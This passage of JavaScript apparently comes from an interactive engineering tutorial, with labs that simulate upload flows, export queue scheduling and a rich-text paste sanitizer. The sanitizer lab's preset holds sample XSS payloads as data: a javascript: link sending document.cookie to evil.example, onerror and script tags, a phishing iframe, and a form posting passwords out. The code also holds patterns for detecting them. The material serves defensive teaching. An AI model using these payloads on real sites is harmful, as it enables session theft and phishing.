          if (my !== runId) return;
          t += s.ms;
          const el = $('#iu-st-' + i);
          el.className = 'st on ' + (s.st === 'done' ? 'done' : s.st);
          el.querySelector('.t').textContent = s.st === 'skip' ? 'skipped' : '+' + (s.ms >= 1000 ? (s.ms / 1000).toFixed(1) + ' s' : Math.round(s.ms) + ' ms');
          setNodes(s.who, s.st);
          if (s.title === 'Embed op committed') collabAt = t;
          if (s.st !== 'skip') log.log((s.st === 'fail' ? '✗ ' : s.st === 'warn' ? '⚠ ' : '✓ ') + esc(s.title), s.st === 'fail' ? 'err' : s.st === 'warn' ? 'warn' : 'ok');
          if (i === r.S.length - 1) finish(r, collabAt);
        }, 550 * (i + 1)));
      });
      setStat(root, '#iu-s-local', '0 ms', 'good');
      setStat(root, '#iu-s-collab', '…');
    }

    function finish(r, collabAt) {
      setNodes([], 'done');
      setStat(root, '#iu-s-collab', collabAt != null ? (collabAt / 1000).toFixed(1) + ' s' : 'never (' + r.ended + ')', collabAt != null ? (collabAt > 10000 ? 'warn' : 'good') : 'bad');
      const through = r.dup || r.ended === 'rejected' ? 0 : r.path === 'proxy' ? r.size * (r.fail === 'expired' ? 1.38 : 1) : 0;
      setStat(root, '#iu-s-api', through ? through.toFixed(1) + ' MB' : '≈ 2 KB (JSON only)', through ? 'bad' : 'good');
      setStat(root, '#iu-s-scale', r.path === 'proxy' ? '≈ 8 GB/s through API pods' : '≈ 4 K small RPS, 0 bytes', r.path === 'proxy' ? 'bad' : 'good');
      if (r.fail === 'revoke' && r.ended === 'ok') setStat(root, '#iu-s-leak', r.cdn === 'public' ? '≈ 24 h (or forever)' : '≤ 5 min', r.cdn === 'public' ? 'bad' : 'good');
      else setStat(root, '#iu-s-leak', '–');
    }

    $('#iu-run').addEventListener('click', runFlow);
  }

  // ---------------- Lab 4: export worker queue ----------------
  function wireExportLab(root, ctx) {
    const $ = (s) => root.querySelector(s);
    const log = sim.logger($('#ex-log'), { max: 80 });
    let S;
    function reset() {
      S = { t: 0, rng: sim.rng(1717), qs: [], ql: [], workers: [], lat: [], abandoned: 0, timeouts: 0, wasted: 0, busy: 0, cap: 0, cache: new Map(), inflight: new Map(), hq: [], hl: [], hp: [], id: 0, coalesced: 0, cacheHits: 0 };
      log.clear();
      log.log('Arrivals: ~98 % small (1–4 s render), ~2 % large (40–240 s). One tick = 1 s of simulated time.', 'info');
      resize();
    }
    const W = () => +$('#ex-workers').value;
    const mode = () => $('#ex-mode').value;
    const nLarge = () => (mode() === 'fifo' ? 0 : Math.max(1, Math.round(W() * 0.25)));
    function resize() {
      const n = W();
      while (S.workers.length < n) S.workers.push({ job: null, ran: 0 });
      while (S.workers.length > n) { const w = S.workers.pop(); if (w.job) S.qs.unshift(w.job); }
      if (mode() === 'fifo') { S.qs = S.qs.concat(S.ql); S.ql = []; }
      else { S.ql = S.ql.concat(S.qs.filter((j) => j.size === 'l')); S.qs = S.qs.filter((j) => j.size !== 'l'); }
    }
    function poisson(l) { let k = 0, p = 1; const L = Math.exp(-l); do { k++; p *= S.rng(); } while (p > L); return k - 1; }
    function mk(size, key, svc, tenant) { return { id: ++S.id, size, key, svc, tenant, arr: S.t, attempts: 0, gaveUp: false }; }
    function enqueue(j) {
      if (mode() === 'cache') {
        if (S.cache.has(j.key)) { S.cacheHits++; if (j.size === 's') S.lat.push({ t: S.t, v: 0.2 }); return; }
        if (S.inflight.has(j.key)) { S.inflight.get(j.key).push(j); S.coalesced++; return; }
        S.inflight.set(j.key, []);
      }
      if (mode() !== 'fifo' && j.size === 'l') S.ql.push(j); else S.qs.push(j);
    }
    function budgetFor(j, lane) { return lane === 'l' ? 600 : +$('#ex-timeout').value; }
    function step() {
      S.t++;
      const n = poisson(+$('#ex-rate').value);
      for (let i = 0; i < n; i++) {
        const large = S.rng() < 0.02;
        const svc = large ? 40 + S.rng() * 200 : 1 + S.rng() * 3;
        enqueue(mk(large ? 'l' : 's', (large ? 'big-' : 'doc-') + Math.floor(S.rng() * 1e6), Math.round(svc * 10) / 10, 't' + Math.floor(S.rng() * 50)));
      }
      const nl = nLarge(), w = S.workers.length;
      S.workers.forEach((wk, idx) => {
        const lane = idx >= w - nl ? 'l' : 's';
        if (wk.job) {
          wk.ran++;
          const j = wk.job, budget = budgetFor(j, wk.lane);
          if (wk.ran >= budget && j.svc > budget) {
            S.timeouts++; S.wasted += wk.ran;
            const waiters = S.inflight.get(j.key) || [];
            if ($('#ex-retry').checked && j.attempts < 3) {
              j.attempts++;
              if (mode() !== 'fifo' && j.size === 'l') S.ql.push(j); else S.qs.push(j);
              if (S.timeouts <= 6 || S.timeouts % 25 === 0) log.log('⏱ ' + (j.size === 'l' ? 'large' : 'small') + ' job #' + j.id + ' killed at ' + budget + ' s (needs ' + Math.round(j.svc) + ' s) → retry ' + j.attempts + '/3 — the same input will time out again', 'warn');
            } else {
              if (S.inflight.has(j.key)) S.inflight.delete(j.key);
              if (S.timeouts <= 6 || S.timeouts % 25 === 0) log.log('✗ job #' + j.id + ' failed after ' + (j.attempts + 1) + ' attempt(s)' + (waiters.length ? ' (+' + waiters.length + ' coalesced requests fail with it)' : ''), 'err');
            }
            wk.job = null; wk.ran = 0;
          } else if (wk.ran >= j.svc) {
            const v = S.t - j.arr;
            if (j.size === 's') S.lat.push({ t: S.t, v });
            if (S.inflight.has(j.key)) {
              const ws = S.inflight.get(j.key); S.inflight.delete(j.key);
              S.cache.set(j.key, S.t);
              if (ws.length) log.log('✓ ' + j.key + ' rendered once → served ' + ws.length + ' coalesced requests from cache', 'ok');
            }
            wk.job = null; wk.ran = 0;
          }
        }
        if (!wk.job) {
          const q = lane === 'l' ? S.ql : S.qs;
          const j = q.shift();
          if (j) { wk.job = j; wk.ran = 0; wk.lane = lane; }
        }
        if (wk.job) S.busy++;
      });
      S.cap += w;
      S.qs.forEach((j) => { if (j.size === 's' && !j.gaveUp && S.t - j.arr > 30) { j.gaveUp = true; S.abandoned++; } });
      S.lat = S.lat.filter((x) => x.t > S.t - 60);
      const ages = S.qs.filter((j) => j.size === 's').map((j) => S.t - j.arr);
      const sample = S.lat.map((x) => x.v).concat(ages).sort((a, b) => a - b);
      const p95 = sample.length ? sample[Math.min(sample.length - 1, Math.floor(sample.length * 0.95))] : 0;
      const waitS = S.qs.filter((j) => j.size === 's').length;
      const waitL = S.qs.filter((j) => j.size === 'l').length + S.ql.length + [...S.inflight.values()].reduce((a, b) => a + b.length, 0);
      S.hq.push(waitS); S.hl.push(waitL); S.hp.push(p95);
      [S.hq, S.hl, S.hp].forEach((a) => { if (a.length > 120) a.shift(); });
      draw(p95);
    }
    function draw(p95) {
      const nl = nLarge(), w = S.workers.length;
      $('#ex-workers-grid').innerHTML = S.workers.map((wk, idx) => {
        const sep = nl && idx === w - nl ? '<i class="sep" title="large lane →"></i>' : '';
        if (!wk.job) return sep + '<i title="idle"></i>';
        const b = budgetFor(wk.job, wk.lane);
        const hot = wk.job.svc > b && wk.ran > 0.8 * b;
        return sep + '<i class="' + (hot ? 'x' : wk.job.size) + '" title="job #' + wk.job.id + ' ' + wk.ran + '/' + Math.round(wk.job.svc) + ' s">' + (wk.job.size === 'l' ? 'L' : 'S') + '</i>';
      }).join('');
      const q = mode() === 'fifo'
        ? ['FIFO: ' + S.qs.length + ' waiting (' + S.qs.filter((j) => j.size === 'l').length + ' large)']
        : ['export-small: ' + S.qs.length, 'export-large: ' + S.ql.length];
      if (mode() === 'cache') q.push('coalesced: ' + S.coalesced, 'cache hits: ' + S.cacheHits);
      q.push('t = ' + S.t + ' s');
      $('#ex-q').innerHTML = q.map((x) => '<span>' + x + '</span>').join('');
      setStat(root, '#ex-s-p95', p95 ? p95.toFixed(1) + ' s' : '–', p95 > 30 ? 'bad' : p95 > 10 ? 'warn' : 'good');
      setStat(root, '#ex-s-abandon', String(S.abandoned), S.abandoned ? 'bad' : 'good');
      setStat(root, '#ex-s-to', String(S.timeouts), S.timeouts > 20 ? 'bad' : S.timeouts ? 'warn' : 'good');
      const waste = S.busy ? S.wasted / S.busy : 0;
      setStat(root, '#ex-s-waste', sim.pct(waste, 0), waste > 0.2 ? 'bad' : waste > 0.05 ? 'warn' : 'good');
      setStat(root, '#ex-s-util', S.cap ? sim.pct(S.busy / S.cap, 0) : '–');
      sim.lineChart($('#ex-c-q'), { series: [{ name: 'waiting: small', color: '#22c55e', data: S.hq }, { name: 'waiting: large', color: '#a78bfa', data: S.hl }], xLabel: 'last 120 s', fmtY: (v) => String(Math.round(v)) });
      sim.lineChart($('#ex-c-lat'), { series: [{ name: 'small export p95 (s)', color: '#f59e0b', data: S.hp }, { name: 'user gives up (30 s)', color: '#ef4444', data: S.hp.map(() => 30) }], xLabel: 'last 120 s', fmtY: (v) => Math.round(v) + ' s' });
    }
    $('#ex-storm').addEventListener('click', () => {
      for (let i = 0; i < 40; i++) { const j = mk('l', 'handbook@rev812/pdf', 150, 'acme'); enqueue(j); }
      log.log('📣 All-hands: 40 × "Download PDF" of the 340-page handbook (≈ 150 s each)' + (mode() === 'cache' ? ' → 1 render, 39 coalesced' : ''), 'warn');
    });
    $('#ex-reset').addEventListener('click', reset);
    $('#ex-workers').addEventListener('input', () => { $('#ex-workers-v').textContent = $('#ex-workers').value; resize(); });
    $('#ex-rate').addEventListener('input', () => { $('#ex-rate-v').textContent = $('#ex-rate').value; });
    $('#ex-mode').addEventListener('change', () => { resize(); log.log('Mode → ' + $('#ex-mode').selectedOptions[0].text, 'info'); });
    reset();
    ctx.interval(step, 150);
  }

  // ---------------- Lab 5: paste sanitizer ----------------
  function wirePasteLab(root, ctx) {
    const $ = (s) => root.querySelector(s);
    const PRESETS = {
      web: [
        '<meta charset="utf-8"><div style="color:#222;background:url(https://tracker.example/p.gif?u=1)">',
        '<h2 onclick="steal()">Release notes 4.2</h2>',
        '<p>Read the <a href="javascript:fetch(\'//evil.example/?c=\'+document.cookie)">full changelog</a> or the <a href="https://example.com/notes" target="_blank">site</a>.</p>',
        '<img src="x" onerror="alert(document.domain)">',
        '<script>alert("xss")<\/script>',
        '<iframe src="https://evil.example/login" width="600"></iframe>',
        '<p style="font-weight:700;position:fixed;top:0;left:0">Session expired, sign in again</p>',
        '<svg><a xlink:href="javascript:alert(1)"><text y="20">click me</text></a></svg>',
        '<p>Chart: <img src="https://cdn.example.com/chart.png" width="400"> <em>Q3 growth</em></p>',
        '<form action="https://evil.example/collect"><input name="password"></form></div>',
      ].join('\n'),
      word: [
        '<html xmlns:o="urn:schemas-microsoft-com:office:office"><head><style>p.MsoNormal{margin:0;font-family:Calibri}</style></head><body>',
        '<!--[if gte mso 9]><xml><o:DocumentProperties><o:Author>Bob</o:Author></o:DocumentProperties></xml><![endif]-->',
        '<p class="MsoNormal"><b><span style="font-size:14.0pt;font-family:Calibri;mso-bidi-font-family:Arial">Quarterly plan</span></b><o:p></o:p></p>',
        '<p class="MsoListParagraph" style="mso-list:l0 level1 lfo1"><span style="mso-list:Ignore">·<span style="font:7.0pt Times">&nbsp;&nbsp;</span></span>Ship <i>search</i> indexing<o:p></o:p></p>',
        '<p class="MsoListParagraph" style="mso-list:l0 level1 lfo1"><span style="mso-list:Ignore">·<span style="font:7.0pt Times">&nbsp;&nbsp;</span></span>Fix <span style="font-weight:bold">export</span> timeouts<o:p></o:p></p>',
        '<p class="MsoNormal"><span style="color:#C00000;text-decoration:underline">Owner: Alice</span><o:p></o:p></p>',
        '<table class="MsoTableGrid" border="1"><tr><td style="width:120pt">Milestone</td><td>Date</td></tr><tr><td>Beta</td><td>Oct 3</td></tr></table>',
        '</body></html>',
      ].join('\n'),
      gdocs: [
        '<meta charset="utf-8"><b style="font-weight:normal;" id="docs-internal-guid-4a1b2c3d-7fff-1e2d-3c4b-5a6978877665">',
        '<h1 dir="ltr" style="line-height:1.38;margin-top:20pt"><span style="font-size:20pt;font-family:Arial;font-weight:400">Design review</span></h1>',
        '<p dir="ltr" style="line-height:1.38"><span style="font-weight:700">Owner</span><span>: Alice — </span><a href="https://docs.example.com/d/abc" style="text-decoration:none"><span style="text-decoration:underline">spec</span></a></p>',
        '<ul><li dir="ltr"><p dir="ltr"><span style="font-style:italic">Indexing lag &lt; 60 s</span></p></li></ul></b>',
      ].join('\n'),
    };
    function excel() {
      const rows = [];
      for (let r = 1; r <= 2000; r++) {
        const cells = [];
        for (let col = 0; col < 20; col++) cells.push('<td>' + (col === 0 ? 'SKU-' + (10000 + r) : ((r * 37 + col * 11) % 997)) + '</td>');
        rows.push('<tr>' + cells.join('') + '</tr>');
      }
      return '<meta charset="utf-8"><table border="0" style="border-collapse:collapse">\n' + rows.join('\n') + '\n</table>';
    }
    const DROP = new Set(['SCRIPT', 'STYLE', 'IFRAME', 'OBJECT', 'EMBED', 'FORM', 'INPUT', 'BUTTON', 'TEXTAREA', 'SELECT', 'META', 'LINK', 'TITLE', 'SVG', 'MATH', 'NOSCRIPT', 'TEMPLATE', 'HEAD', 'XML', 'BASE']);
    const DANGER_TAGS = new Set(['SCRIPT', 'IFRAME', 'OBJECT', 'EMBED', 'FORM', 'SVG', 'MATH', 'BASE']);
    const BLOCKS = new Set(['P', 'DIV', 'H1', 'H2', 'H3', 'H4', 'H5', 'H6', 'LI', 'BLOCKQUOTE', 'PRE']);
    const PASS = new Set(['SPAN', 'FONT', 'SUB', 'SUP', 'CODE', 'SMALL', 'MARK', 'ABBR', 'LABEL', 'UL', 'OL', 'BODY', 'HTML', 'TBODY', 'THEAD', 'SECTION', 'ARTICLE', 'HEADER', 'FOOTER', 'MAIN', 'CENTER']);
    const CELL_CAP = 20000, ROW_CAP = 200;

    function allowlist(html) {
      const notes = new Map();
      const note = (k, kind) => { const n = notes.get(k) || { n: 0, kind: kind || 'n' }; n.n++; notes.set(k, n); };
      const doc = new DOMParser().parseFromString(html, 'text/html');
      const out = [];
      let cellsTotal = 0, nodes = 0;
      const lastNl = () => !out.length || out[out.length - 1].t === 'nl' || out[out.length - 1].t === 'mk';
      const same = (a, b) => !!a.b === !!b.b && !!a.i === !!b.i && !!a.u === !!b.u && (a.link || '') === (b.link || '');
      function text(s, a) {
        if (!s) return;
        if (!s.trim() && lastNl()) return;
        const prev = out[out.length - 1];
        if (prev && prev.t === 'text' && same(prev.a, a)) prev.s += s; else out.push({ t: 'text', s, a: Object.assign({}, a) });
      }
      function nl(blk) { if (lastNl() && out.length) { if (blk !== 'p' && out[out.length - 1].t === 'nl') out[out.length - 1].blk = blk; return; } if (!out.length) return; out.push({ t: 'nl', blk }); }
      function styleMarks(el, a) {
        const st = el.getAttribute('style');
        if (!st) return a;
        const n = Object.assign({}, a);
        if (/font-weight\s*:\s*(bold|[6-9]00)/i.test(st)) n.b = true;
        if (/font-weight\s*:\s*(normal|[1-4]00)/i.test(st)) n.b = false;
        if (/font-style\s*:\s*italic/i.test(st)) n.i = true;
        if (/text-decoration[^;]*underline/i.test(st)) n.u = true;
        if (/url\(/i.test(st)) note('CSS url() (tracking pixel) dropped', 'x');
        if (/position\s*:\s*(fixed|absolute)/i.test(st)) note('position:fixed overlay dropped (UI redress)', 'x');
        if (/mso-/i.test(st)) note('Word mso-* styles dropped');
        if (/font-family|font-size|color|margin|line-height|width|font\s*:/i.test(st)) note('fonts / sizes / colors / margins dropped (not in the paste allowlist)');
        return n;
      }
      function walk(node, a, inCell) {
        for (const ch of Array.from(node.childNodes)) {
          nodes++;
          if (ch.nodeType === 8) { note('HTML comments (incl. Word conditional XML) dropped'); continue; }
          if (ch.nodeType === 3) { text(ch.data.replace(/\s+/g, ' '), a); continue; }
          if (ch.nodeType !== 1) continue;
          const tag = ch.tagName.toUpperCase();
          if (tag.includes(':')) { note('<' + tag.toLowerCase() + '> Office XML dropped'); continue; }
          if (DROP.has(tag)) { note('<' + tag.toLowerCase() + '> dropped' + (DANGER_TAGS.has(tag) ? ' (would execute / load)' : ''), DANGER_TAGS.has(tag) ? 'x' : 'n'); continue; }
          for (const at of Array.from(ch.attributes)) {
            const nm = at.name.toLowerCase();
            if (nm.startsWith('on')) note(nm + '= handler removed', 'x');
            else if (nm === 'class' && /^Mso/.test(at.value)) note('Word class="Mso…" removed');
            else if (nm === 'id' && /docs-internal-guid/.test(at.value)) note('Docs → Docs paste: model slice from the private clipboard type is used; HTML is the fallback', 'i');
            else if (!['style', 'href', 'src', 'colspan', 'rowspan', 'width', 'height', 'dir', 'class', 'id', 'border'].includes(nm)) note('attribute ' + nm + ' removed', nm.includes('href') ? 'x' : 'n');
          }
          if (/mso-list\s*:\s*ignore/i.test(ch.getAttribute('style') || '')) { note('Word fake bullet glyph removed (list kept)'); continue; }
          const na = Object.assign({}, styleMarks(ch, a));
          if (tag === 'B' || tag === 'STRONG') { if (!/font-weight\s*:\s*normal/i.test(ch.getAttribute('style') || '')) na.b = true; }
          else if (tag === 'I' || tag === 'EM') na.i = true;
          else if (tag === 'U') na.u = true;
          if (tag === 'A') {
            const href = (ch.getAttribute('href') || '').trim();
            if (/^(https?:|mailto:)/i.test(href)) na.link = href;
            else if (/^javascript:/i.test(href)) note('javascript: URL removed (link text kept)', 'x');
            else if (href) note('non-http(s) link removed');
          }
          if (tag === 'IMG') {
            const src = ch.getAttribute('src') || '';
            if (/^data:image\//i.test(src)) { note('data: image → uploaded as a blob (signed URL flow)', 'i'); out.push({ t: 'obj', src: 'data:…' }); }
            else if (/^https?:/i.test(src)) { note('external image → fetched server-side (SSRF-safe proxy) → stored as blob', 'i'); out.push({ t: 'obj', src }); }
            else note('image with unusable src dropped');
            continue;
          }
          if (tag === 'BR') { if (inCell) text(' ', na); else nl('p'); continue; }
          if (tag === 'TABLE') {
            const trs = Array.from(ch.querySelectorAll('tr'));
            const cells = ch.querySelectorAll('td,th').length;
            cellsTotal += cells;
            const keep = cells > CELL_CAP ? trs.slice(0, ROW_CAP) : trs;
            if (cells > CELL_CAP) note('table of ' + sim.fmt(cells) + ' cells > ' + sim.fmt(CELL_CAP) + ' cap → first ' + ROW_CAP + ' rows kept; offered "paste as plain text" / "link a Sheet"', 'w');
            if (inCell) { note('nested table flattened'); walk(ch, na, true); continue; }
            if (!lastNl()) out.push({ t: 'nl', blk: 'p' });
            out.push({ t: 'mk', ch: 'TS' });
            keep.forEach((tr) => {
              out.push({ t: 'mk', ch: 'RS' });
              Array.from(tr.children).forEach((td) => { out.push({ t: 'mk', ch: 'CS' }); walk(td, styleMarks(td, na), true); });
            });
            out.push({ t: 'mk', ch: 'TE' });
            continue;
          }
          if (!BLOCKS.has(tag) && !PASS.has(tag) && !['B', 'STRONG', 'I', 'EM', 'U', 'A', 'TR', 'TD', 'TH'].includes(tag)) note('<' + tag.toLowerCase() + '> unwrapped (text kept)');
          walk(ch, na, inCell);
          if (BLOCKS.has(tag)) {
            if (inCell) text(' ', na);
            else nl(/^H[12]$/.test(tag) ? 'h1' : /^H[3-6]$/.test(tag) ? 'h2' : tag === 'LI' || /MsoListParagraph/.test(ch.getAttribute('class') || '') ? 'li' : 'p');
          }
        }
      }
      walk(doc.body, {}, false);
      if (out.length && !lastNl()) out.push({ t: 'nl', blk: 'p' });
      return { out, notes, cellsTotal, nodes };
    }

    function vectors(html) {
      const doc = new DOMParser().parseFromString(html, 'text/html');
      const v = [];
      const all = Array.from(doc.querySelectorAll('*'));
      doc.querySelectorAll('script').forEach(() => v.push('<script> executes in the docs origin'));
      all.forEach((el) => Array.from(el.attributes).forEach((at) => {
        if (/^on/i.test(at.name)) v.push('<' + el.tagName.toLowerCase() + ' ' + at.name + '=…> executes (no click needed for onerror/onload)');
        if (/href$/i.test(at.name) && /^\s*javascript:/i.test(at.value)) v.push('javascript: URL on <' + el.tagName.toLowerCase() + '> executes on click');
      }));
      doc.querySelectorAll('iframe,object,embed').forEach((el) => v.push('<' + el.tagName.toLowerCase() + '> loads an attacker page inside the doc (phishing)'));
      doc.querySelectorAll('form').forEach(() => v.push('<form> posts what users type to an attacker'));
      all.forEach((el) => { const st = el.getAttribute('style') || ''; if (/url\(/i.test(st)) v.push('CSS url() pixel leaks every viewer\'s IP'); if (/position\s*:\s*fixed/i.test(st)) v.push('position:fixed overlay fakes a sign-in prompt'); });
      doc.querySelectorAll('img[src^="http"]').forEach(() => v.push('hot-linked external image leaks viewer IP + referrer'));
      return v;
    }

    function modelPreview(out) {
      const html = [];
      let para = [], paras = 0, tbl = null, row = null, cell = null, rowsShown = 0;
      const inl = (it) => {
        if (it.t === 'obj') return '<span class="dm-img">🖼 blob ← ' + esc(it.src.slice(0, 40)) + '</span>';
        let h = esc(it.s);
        if (it.a.b) h = '<b>' + h + '</b>';
        if (it.a.i) h = '<i>' + h + '</i>';
        if (it.a.u) h = '<u>' + h + '</u>';
        if (it.a.link) h = '<a>' + h + '</a>';
        return h;
      };
      for (const it of out) {
        if (paras > 60) break;
        if (it.t === 'mk') {
          if (it.ch === 'TS') { tbl = []; rowsShown = 0; }
          else if (it.ch === 'RS') { row = []; if (rowsShown++ < 12) tbl.push(row); }
          else if (it.ch === 'CS') { cell = []; row.push(cell); }
          else { html.push('<table>' + tbl.map((r) => '<tr>' + r.map((c0) => '<td>' + c0.join('') + '</td>').join('') + '</tr>').join('') + '</table>' + (rowsShown > 12 ? '<p style="color:#64748b">… ' + (rowsShown - 12) + ' more rows</p>' : '')); tbl = row = cell = null; paras++; }
          continue;
        }
        if (tbl) { if (it.t !== 'nl') cell.push(inl(it)); continue; }
        if (it.t === 'nl') {
          const inner = para.join('') || '&nbsp;';
          html.push(it.blk === 'h1' ? '<h3>' + inner + '</h3>' : it.blk === 'h2' ? '<p><b>' + inner + '</b></p>' : it.blk === 'li' ? '<p>• ' + inner + '</p>' : '<p>' + inner + '</p>');
          para = []; paras++;
        } else para.push(inl(it));
      }
      return html.join('');
    }

    function opsFor(out) {
      let idx = 1, text = '';
      const ops = [];
      const MK = { TS: '\\u0010', RS: '\\u0012', CS: '\\u001c', TE: '\\u0011' };
      out.forEach((it) => {
        const start = idx;
        if (it.t === 'text') {
          text += it.s; idx += it.s.length;
          const st = {};
          if (it.a.b) st.bold = true; if (it.a.i) st.italic = true; if (it.a.u) st.underline = true; if (it.a.link) st.link = { url: it.a.link };
          if (Object.keys(st).length) ops.push({ updateTextStyle: { range: { startIndex: start, endIndex: idx }, textStyle: st, fields: Object.keys(st).join(',') } });
        } else if (it.t === 'nl') {
          text += '\n'; idx++;
          if (it.blk !== 'p') ops.push(it.blk === 'li' ? { createParagraphBullets: { range: { startIndex: idx - 1, endIndex: idx } } } : { updateParagraphStyle: { range: { startIndex: idx - 1, endIndex: idx }, paragraphStyle: { namedStyleType: it.blk === 'h1' ? 'HEADING_1' : 'HEADING_2' } } });
        } else if (it.t === 'obj') { text += '\ufffc'; idx++; ops.push({ insertInlineImage: { location: { index: start }, blobId: 'b_pending…' } }); }
        else { text += MK[it.ch]; idx++; }
      });
      return { text, ops, chars: idx - 1 };
    }

    function run() {
      const html = $('#ps-in').value;
      const mode = $('#ps-mode').value;
      const list = [];
      const inBytes = new Blob([html]).size;
      setStat(root, '#ps-s-in', sim.fmtBytes(inBytes));
      if (mode !== 'allow') {
        let h = html, removed = 0;
        if (mode === 'block') h = html.replace(/<script[\s\S]*?<\/script>/gi, () => { removed++; return ''; });
        const v = vectors(h);
        if (removed) list.push('<div class="n">&lt;script&gt; removed ×' + removed + ' (blocklist)</div>');
        v.forEach((x) => list.push('<div class="d">⚠ ' + esc(x) + '</div>'));
        if (!v.length) list.push('<div class="n">No known vectors found — which proves nothing: blocklists only know yesterday\'s tricks.</div>');
        $('#ps-list').innerHTML = list.join('');
        $('#ps-prev').innerHTML = '<p style="color:#b91c1c"><b>Not rendered on purpose.</b> This mode would put the HTML below into a live DOM in the docs origin, and it would be stored and served to every collaborator.</p>';
        $('#ps-ops').textContent = '// no ops: the model is bypassed (HTML stored as-is)\n' + h.slice(0, 1500) + (h.length > 1500 ? '\n…' : '');
        const cells = (h.match(/<td/gi) || []).length;
        const est = ((h.match(/<[a-z]/gi) || []).length * 0.003 + cells * 0.05) * 4.5;
        setStat(root, '#ps-s-out', 'n/a (raw HTML)', 'warn');
        setStat(root, '#ps-s-rm', String(removed), removed ? '' : 'warn');
        setStat(root, '#ps-s-xss', String(v.length), v.length ? 'bad' : 'warn');
        setStat(root, '#ps-s-cost', est >= 1000 ? (est / 1000).toFixed(1) + ' s' : Math.round(est) + ' ms', est > 1000 ? 'bad' : est > 100 ? 'warn' : 'good');
        return;
      }
      const r = allowlist(html);
      const o = opsFor(r.out);
      const kindCls = { x: '', n: 'n', i: 'n', w: 'd' };
      const items = Array.from(r.notes.entries()).sort((a, b) => (a[1].kind === 'x' ? -1 : 0) - (b[1].kind === 'x' ? -1 : 0));
      items.forEach(([k, n]) => list.push('<div class="' + kindCls[n.kind] + '">' + (n.kind === 'x' ? '🛡 neutralized: ' : n.kind === 'i' ? 'ℹ ' : n.kind === 'w' ? '⚠ ' : '') + esc(k) + (n.n > 1 ? ' ×' + n.n : '') + '</div>'));
      $('#ps-list').innerHTML = list.join('') || '<div class="n">Nothing to remove.</div>';
      $('#ps-prev').innerHTML = modelPreview(r.out) || '<p>(empty)</p>';
      const shown = o.ops.slice(0, 6);
      const payload = JSON.stringify([{ insertText: { location: { index: 1 }, text: o.text } }].concat(o.ops)).length;
      $('#ps-ops').textContent = JSON.stringify({ insertText: { location: { index: 1 }, text: o.text.length > 90 ? o.text.slice(0, 90) + '…' : o.text } }) + '\n' + shown.map((x) => JSON.stringify(x)).join('\n') + (o.ops.length > shown.length ? '\n… +' + (o.ops.length - shown.length) + ' more ops' : '') + '\n// ' + (1 + o.ops.length) + ' ops, ' + sim.fmtBytes(payload) + ' as one undo group' + (payload > 256e3 ? ' → over the 256 KB op cap: split into batches' : '');
      const keptCells = (o.text.match(/\u001c|\\u001c/g) || []).length;
      const est = (r.nodes * 0.003 + keptCells * 0.05) * 4.5;
      const totalRemoved = items.reduce((s, [, n]) => s + (n.kind === 'i' ? 0 : n.n), 0);
      setStat(root, '#ps-s-out', sim.fmt(o.chars), 'good');
      setStat(root, '#ps-s-rm', String(totalRemoved));
      setStat(root, '#ps-s-xss', '0', 'good');
      setStat(root, '#ps-s-cost', (est >= 1000 ? (est / 1000).toFixed(1) + ' s' : Math.round(est) + ' ms') + (r.cellsTotal > CELL_CAP ? ' (capped)' : ''), est > 1000 ? 'bad' : est > 150 ? 'warn' : 'good');
    }

    function load() {
      const p = $('#ps-preset').value;
      $('#ps-in').value = p === 'excel' ? excel() : PRESETS[p];
      run();
    }
    $('#ps-preset').addEventListener('change', load);
    $('#ps-mode').addEventListener('change', run);
    $('#ps-run').addEventListener('click', run);
    load();
  }
})();
